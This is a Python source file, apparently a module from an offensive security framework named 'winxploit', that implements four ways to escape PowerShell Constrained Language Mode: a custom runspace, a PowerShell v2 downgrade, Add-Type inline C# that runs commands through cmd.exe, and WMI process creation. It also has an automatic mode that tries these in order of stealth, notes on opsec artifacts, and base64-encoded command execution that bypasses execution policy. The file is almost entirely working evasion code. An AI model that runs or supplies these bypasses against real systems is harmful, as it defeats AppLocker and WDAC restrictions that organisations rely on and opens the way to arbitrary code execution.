"""
winxploit.modules.evasion.clm - Constrained Language Mode Bypass
=================================================================

Escapes PowerShell Constrained Language Mode (CLM), which restricts
the use of .NET types, COM objects, and advanced PowerShell features.
CLM is enforced by AppLocker, WDAC, or Group Policy to limit the
attack surface available to scripts.

Techniques implemented:

1. **Custom Runspace** -- Creates a new ``System.Management.Automation``
   PowerShell runspace that is not subject to the CLM policy of the
   calling process, allowing full language mode execution.

2. **PowerShell Downgrade (v2)** -- Launches PowerShell version 2.0,
   which predates CLM and always runs in Full Language Mode.  Requires
   the .NET Framework 2.0 feature to be installed.

3. **Add-Type / C# Inline** -- Uses ``Add-Type`` with inline C# code
   to execute arbitrary logic via the C# compiler, bypassing CLM
   restrictions on direct .NET type usage.

4. **WMI Win32_Process** -- Spawns a new process via WMI
   ``Win32_Process.Create``, which executes outside the CLM-restricted
   PowerShell session.

MITRE ATT&CK: T1059.001 (Command and Scripting Interpreter: PowerShell)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import textwrap
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# PowerShell templates
# ---------------------------------------------------------------------------

# Custom runspace bypass
_RUNSPACE_BYPASS_PS = textwrap.dedent(r"""
$Runspace = [runspacefactory]::CreateRunspace()
$Runspace.Open()
$Pipeline = $Runspace.CreatePipeline()
$Pipeline.Commands.AddScript("{COMMAND}")
$Pipeline.Commands.Add("Out-String")
$results = $Pipeline.Invoke()
$Runspace.Close()
foreach ($r in $results) {{ Write-Output $r }}
Write-Output "CLM_RUNSPACE_SUCCESS"
""").strip()

# PowerShell v2 downgrade
_DOWNGRADE_BYPASS_CMD = (
    'powershell.exe -Version 2 -NoProfile -NonInteractive '
    '-ExecutionPolicy Bypass -Command "{COMMAND}; '
    'Write-Output CLM_DOWNGRADE_SUCCESS"'
)

# Add-Type C# inline execution
_ADDTYPE_BYPASS_PS = textwrap.dedent(r"""
$code = @"
using System;
using System.Diagnostics;
public class CLMBypass {{
    public static string Execute(string cmd) {{
        var psi = new ProcessStartInfo();
        psi.FileName = "cmd.exe";
        psi.Arguments = "/c " + cmd;
        psi.RedirectStandardOutput = true;
        psi.UseShellExecute = false;
        psi.CreateNoWindow = true;
        var p = Process.Start(psi);
        string output = p.StandardOutput.ReadToEnd();
        p.WaitForExit();
        return output;
    }}
}}
"@
Add-Type -TypeDefinition $code -Language CSharp
$result = [CLMBypass]::Execute("{COMMAND}")
Write-Output $result
Write-Output "CLM_ADDTYPE_SUCCESS"
""").strip()

# WMI process creation bypass
_WMI_BYPASS_PS = textwrap.dedent(r"""
$outputFile = "$env:TEMP\clm_wmi_output_$([guid]::NewGuid().ToString('N').Substring(0,8)).txt"
$fullCmd = "cmd.exe /c {COMMAND} > `"$outputFile`" 2>&1"
$process = ([wmiclass]"Win32_Process").Create($fullCmd)
if ($process.ReturnValue -eq 0) {{
    Start-Sleep -Seconds 3
    if (Test-Path $outputFile) {{
        $content = Get-Content $outputFile -Raw
        Write-Output $content
        Remove-Item $outputFile -Force -ErrorAction SilentlyContinue
    }}
    Write-Output "CLM_WMI_SUCCESS"
}} else {{
    Write-Output "CLM_WMI_FAILED:Process creation returned $($process.ReturnValue)"
}}
""").strip()


class CLMBypassModule(BaseModule):
    """Escape PowerShell Constrained Language Mode (CLM).

    CLM restricts PowerShell to a safe subset of the language,
    blocking .NET type usage, COM objects, and other advanced
    features.  This module provides multiple techniques for
    escaping CLM to achieve Full Language Mode execution.
    """

    # -- Module metadata ----------------------------------------------------

    name = "evasion/clm"
    description = (
        "Escape PowerShell Constrained Language Mode (CLM) "
        "to execute unrestricted PowerShell commands"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1059/001/",
        "https://www.ired.team/offensive-security/code-execution/powershell-constrained-language-mode-bypass",
        "https://github.com/padovah4ck/PSByPassCLM",
    ]
    mitre_attack = ["T1059.001"]
    target_os = ["Windows 10", "Windows 11", "Windows Server 2016",
                 "Windows Server 2019", "Windows Server 2022"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "Process creation events (powershell.exe -Version 2, cmd.exe)",
        "WMI activity (Win32_Process.Create for WMI technique)",
        "Temporary file creation (WMI technique output capture)",
        "C# compiler invocation (Add-Type technique)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Instance state -----------------------------------------------------

    _technique_used: str

    def __init__(self) -> None:
        self._technique_used = ""
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="TECHNIQUE",
            description="CLM bypass technique to use",
            option_type=OptionType.ENUM,
            required=True,
            default="auto",
            choices=[
                "runspace",
                "downgrade",
                "addtype",
                "wmi",
                "auto",
            ],
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute in Full Language Mode",
            option_type=OptionType.STRING,
            required=True,
            default="whoami; $ExecutionContext.SessionState.LanguageMode",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Check if CLM is active and bypass is needed."""
        try:
            # Check current language mode
            stdout, _, rc = await self._exec(
                session,
                'powershell.exe -NoProfile -NonInteractive -Command '
                '"$ExecutionContext.SessionState.LanguageMode"',
            )
            if rc == 0 and stdout:
                mode = stdout.strip()
                if "ConstrainedLanguage" in mode:
                    return CheckResult.likely_vulnerable(
                        confidence=0.95,
                        details=f"PowerShell is in Constrained Language Mode ({mode}). Bypass applicable.",
                    )
                elif "FullLanguage" in mode:
                    return CheckResult.not_vulnerable(
                        details=f"PowerShell is already in Full Language Mode ({mode}). No bypass needed.",
                    )
                else:
                    return CheckResult.likely_vulnerable(
                        confidence=0.7,
                        details=f"PowerShell language mode: {mode}. Bypass may be applicable.",
                    )

            return CheckResult.likely_vulnerable(
                confidence=0.5,
                details="Could not determine language mode; bypass may be needed.",
            )
        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"CLM check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute the CLM bypass to run a command in Full Language Mode."""
        start_time = datetime.now(UTC)
        technique = self.get_option("TECHNIQUE")
        command = self.get_option("COMMAND")
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  CLM BYPASS")
        output_lines.append("=" * 70)
        output_lines.append("")

        # Sanitize the user-supplied command to prevent injection
        # Note: we only reject injection metacharacters; the command
        # itself is intended to be executed so we allow most content
        try:
            sanitize_command_arg(command)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Invalid COMMAND option: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append(f"[*] Command to execute: {command}")
        output_lines.append("")

        # First, check current language mode
        mode = await self._get_language_mode(session)
        output_lines.append(f"[*] Current language mode: {mode}")

        if "FullLanguage" in mode:
            output_lines.append("[*] Already in Full Language Mode -- executing command directly")
            stdout, stderr, rc = await self._exec(
                session,
                f'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass '
                f'-Command "{self._escape_ps(command)}"',
            )
            output_lines.append("")
            output_lines.append("[+] Command output:")
            output_lines.append(stdout or "(no output)")

            end_time = datetime.now(UTC)
            return ModuleResult.ok(
                output="\n".join(output_lines),
                structured_data={
                    "technique": "none_needed",
                    "language_mode": mode,
                    "command_output": stdout or "",
                },
                start_time=start_time,
                end_time=end_time,
            )

        output_lines.append("")

        try:
            if technique == "auto":
                result = await self._auto_bypass(session, command, output_lines, artifacts)
            elif technique == "runspace":
                result = await self._runspace_bypass(session, command, output_lines, artifacts)
            elif technique == "downgrade":
                result = await self._downgrade_bypass(session, command, output_lines, artifacts)
            elif technique == "addtype":
                result = await self._addtype_bypass(session, command, output_lines, artifacts)
            elif technique == "wmi":
                result = await self._wmi_bypass(session, command, output_lines, artifacts)
            else:
                return ModuleResult.failure(
                    error=f"Unknown technique: {technique}",
                    output="\n".join(output_lines),
                )

            if not result:
                return ModuleResult.failure(
                    error="CLM bypass failed -- all attempted techniques unsuccessful",
                    output="\n".join(output_lines),
                )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"CLM bypass execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  CLM BYPASS COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "technique": self._technique_used,
                "original_mode": mode,
                "command": command,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1059.001"],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Technique Implementations
    # ======================================================================

    async def _auto_bypass(
        self,
        session: Any,
        command: str,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Try CLM bypass techniques in order of stealth and reliability."""
        output_lines.append("[*] Auto mode: trying techniques in order ...")
        output_lines.append("")

        # 1. Custom runspace (most reliable for in-process bypass)
        output_lines.append("[*] Attempting custom runspace bypass ...")
        if await self._runspace_bypass(session, command, output_lines, artifacts):
            return True
        output_lines.append("[-] Runspace bypass failed, trying next ...")
        output_lines.append("")

        # 2. Add-Type / C# inline
        output_lines.append("[*] Attempting Add-Type C# bypass ...")
        if await self._addtype_bypass(session, command, output_lines, artifacts):
            return True
        output_lines.append("[-] Add-Type bypass failed, trying next ...")
        output_lines.append("")

        # 3. PowerShell v2 downgrade
        output_lines.append("[*] Attempting PowerShell v2 downgrade ...")
        if await self._downgrade_bypass(session, command, output_lines, artifacts):
            return True
        output_lines.append("[-] Downgrade bypass failed, trying next ...")
        output_lines.append("")

        # 4. WMI process creation
        output_lines.append("[*] Attempting WMI process creation bypass ...")
        if await self._wmi_bypass(session, command, output_lines, artifacts):
            return True
        output_lines.append("[-] WMI bypass failed")

        return False

    async def _runspace_bypass(
        self,
        session: Any,
        command: str,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Create a custom PowerShell runspace in Full Language Mode.

        Instantiates a new ``System.Management.Automation.PowerShell``
        runspace that is not bound by the CLM policy of the calling
        process.  The command is executed within this new runspace.
        """
        output_lines.append("[*] Technique: Custom PowerShell Runspace")
        output_lines.append("[*] Creating new runspace in Full Language Mode ...")

        ps_script = _RUNSPACE_BYPASS_PS.replace("{COMMAND}", self._escape_ps(command))
        encoded = await self._encode_ps_command(session, ps_script)

        if encoded:
            cmd = (
                f'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass '
                f'-EncodedCommand {encoded}'
            )
        else:
            cmd = (
                f'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass '
                f'-Command "{self._escape_ps(ps_script)}"'
            )

        stdout, stderr, rc = await self._exec(session, cmd)

        if "CLM_RUNSPACE_SUCCESS" in (stdout or ""):
            # Extract command output (everything before the success marker)
            cmd_output = (stdout or "").replace("CLM_RUNSPACE_SUCCESS", "").strip()
            output_lines.append("[+] Custom runspace bypass successful")
            output_lines.append("[+] Command output:")
            output_lines.append(cmd_output or "(no output)")
            self._technique_used = "runspace"
            return True

        output_lines.append(f"[-] Runspace bypass failed: {(stderr or stdout or 'unknown').strip()}")
        return False

    async def _downgrade_bypass(
        self,
        session: Any,
        command: str,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Launch PowerShell v2 which does not enforce CLM.

        PowerShell 2.0 predates CLM and always runs in Full Language
        Mode.  This technique requires the .NET Framework 2.0 optional
        feature to be installed on the target.

        NOTE: PowerShell v2 is deprecated and removed in recent Windows
        builds.  Many hardened environments explicitly disable it via
        Group Policy or DISM.  This technique is a fallback.
        """
        output_lines.append("[*] Technique: PowerShell v2 Downgrade Attack")
        output_lines.append("[!] WARNING: PowerShell v2 is deprecated and may not be available")
        output_lines.append("[*] Checking .NET 2.0 / 3.5 availability ...")

        # Check if .NET 2.0 is available
        check_cmd = (
            'reg query "HKLM\\SOFTWARE\\Microsoft\\NET Framework Setup\\NDP\\v2.0.50727" '
            '/v Install 2>nul'
        )
        stdout, _, rc = await self._exec(session, check_cmd)

        # Also check .NET 3.5 which includes 2.0
        check_35_cmd = (
            'reg query "HKLM\\SOFTWARE\\Microsoft\\NET Framework Setup\\NDP\\v3.5" '
            '/v Install 2>nul'
        )
        stdout35, _, rc35 = await self._exec(session, check_35_cmd)

        net2_available = (rc == 0 and "0x1" in (stdout or "")) or (
            rc35 == 0 and "0x1" in (stdout35 or "")
        )

        if not net2_available:
            output_lines.append("[-] .NET Framework 2.0/3.5 is not installed -- downgrade not possible")
            # Check if PowerShell v2 engine is available
            ps2_check = (
                'powershell.exe -NoProfile -NonInteractive -Command '
                '"Get-WindowsOptionalFeature -Online -FeatureName MicrosoftWindowsPowerShellV2 '
                '2>$null | Select-Object -ExpandProperty State"'
            )
            stdout2, _, rc2 = await self._exec(session, ps2_check)
            if "Enabled" not in (stdout2 or ""):
                output_lines.append("[-] PowerShell v2 engine is not enabled")
                return False

        output_lines.append("[*] Launching PowerShell v2 ...")
        cmd = _DOWNGRADE_BYPASS_CMD.replace("{COMMAND}", self._escape_ps(command))
        stdout, stderr, rc = await self._exec(session, cmd)

        if "CLM_DOWNGRADE_SUCCESS" in (stdout or ""):
            cmd_output = (stdout or "").replace("CLM_DOWNGRADE_SUCCESS", "").strip()
            output_lines.append("[+] PowerShell v2 downgrade successful")
            output_lines.append("[+] Command output:")
            output_lines.append(cmd_output or "(no output)")
            self._technique_used = "downgrade"
            artifacts.append(Artifact(
                artifact_type="memory",
                path="powershell.exe -Version 2",
                action=ArtifactAction.CREATED,
                description="PowerShell v2 process spawned for CLM bypass",
            ))
            return True

        output_lines.append(f"[-] Downgrade failed: {(stderr or stdout or 'unknown').strip()}")
        return False

    async def _addtype_bypass(
        self,
        session: Any,
        command: str,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Use Add-Type with C# code to bypass CLM restrictions.

        Compiles inline C# code using ``Add-Type``, which is sometimes
        allowed even in CLM because it uses the C# compiler rather
        than direct .NET type instantiation.
        """
        output_lines.append("[*] Technique: Add-Type C# Inline Compilation")
        output_lines.append("[*] Compiling C# wrapper for command execution ...")

        ps_script = _ADDTYPE_BYPASS_PS.replace("{COMMAND}", command.replace('"', '\\"'))
        encoded = await self._encode_ps_command(session, ps_script)

        if encoded:
            cmd = (
                f'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass '
                f'-EncodedCommand {encoded}'
            )
        else:
            cmd = (
                f'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass '
                f'-Command "{self._escape_ps(ps_script)}"'
            )

        stdout, stderr, rc = await self._exec(session, cmd)

        if "CLM_ADDTYPE_SUCCESS" in (stdout or ""):
            cmd_output = (stdout or "").replace("CLM_ADDTYPE_SUCCESS", "").strip()
            output_lines.append("[+] Add-Type C# bypass successful")
            output_lines.append("[+] Command output:")
            output_lines.append(cmd_output or "(no output)")
            self._technique_used = "addtype"
            return True

        output_lines.append(f"[-] Add-Type bypass failed: {(stderr or stdout or 'unknown').strip()}")
        return False

    async def _wmi_bypass(
        self,
        session: Any,
        command: str,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Spawn a process via WMI Win32_Process.Create.

        Creates a new process via WMI that executes outside the
        CLM-restricted PowerShell session.  Output is captured via
        a temporary file.
        """
        output_lines.append("[*] Technique: WMI Win32_Process.Create")
        output_lines.append("[*] Spawning process via WMI ...")

        ps_script = _WMI_BYPASS_PS.replace("{COMMAND}", command.replace('"', '\\"'))
        encoded = await self._encode_ps_command(session, ps_script)

        if encoded:
            cmd = (
                f'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass '
                f'-EncodedCommand {encoded}'
            )
        else:
            cmd = (
                f'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass '
                f'-Command "{self._escape_ps(ps_script)}"'
            )

        stdout, stderr, rc = await self._exec(session, cmd)

        if "CLM_WMI_SUCCESS" in (stdout or ""):
            cmd_output = (stdout or "").replace("CLM_WMI_SUCCESS", "").strip()
            output_lines.append("[+] WMI process creation bypass successful")
            output_lines.append("[+] Command output:")
            output_lines.append(cmd_output or "(no output)")
            self._technique_used = "wmi"
            artifacts.append(Artifact(
                artifact_type="memory",
                path="WMI Win32_Process.Create",
                action=ArtifactAction.CREATED,
                description="Process spawned via WMI for CLM bypass",
            ))
            return True

        output_lines.append(f"[-] WMI bypass failed: {(stderr or stdout or 'unknown').strip()}")
        return False

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _get_language_mode(self, session: Any) -> str:
        """Get the current PowerShell language mode."""
        stdout, _, _ = await self._exec(
            session,
            'powershell.exe -NoProfile -NonInteractive -Command '
            '"$ExecutionContext.SessionState.LanguageMode"',
        )
        return (stdout or "Unknown").strip()

    async def _encode_ps_command(self, session: Any, script: str) -> str | None:
        """Base64 encode a PowerShell script for -EncodedCommand."""
        safe_script = script.replace("'", "''").replace("\n", "; ")
        cmd = (
            f'powershell.exe -NoProfile -NonInteractive -Command "'
            f"$bytes = [System.Text.Encoding]::Unicode.GetBytes('{safe_script}'); "
            f"[Convert]::ToBase64String($bytes)"
            f'"'
        )
        stdout, _, rc = await self._exec(session, cmd)
        if rc == 0 and stdout and stdout.strip():
            encoded = stdout.strip().split("\n")[0].strip()
            if len(encoded) > 10:
                return encoded
        return None

    @staticmethod
    def _escape_ps(script: str) -> str:
        """Escape a PowerShell script for embedding in a double-quoted cmd."""
        return script.replace('"', '\\"').replace("\n", "; ")

    async def _exec(
        self, session: Any, command: str
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
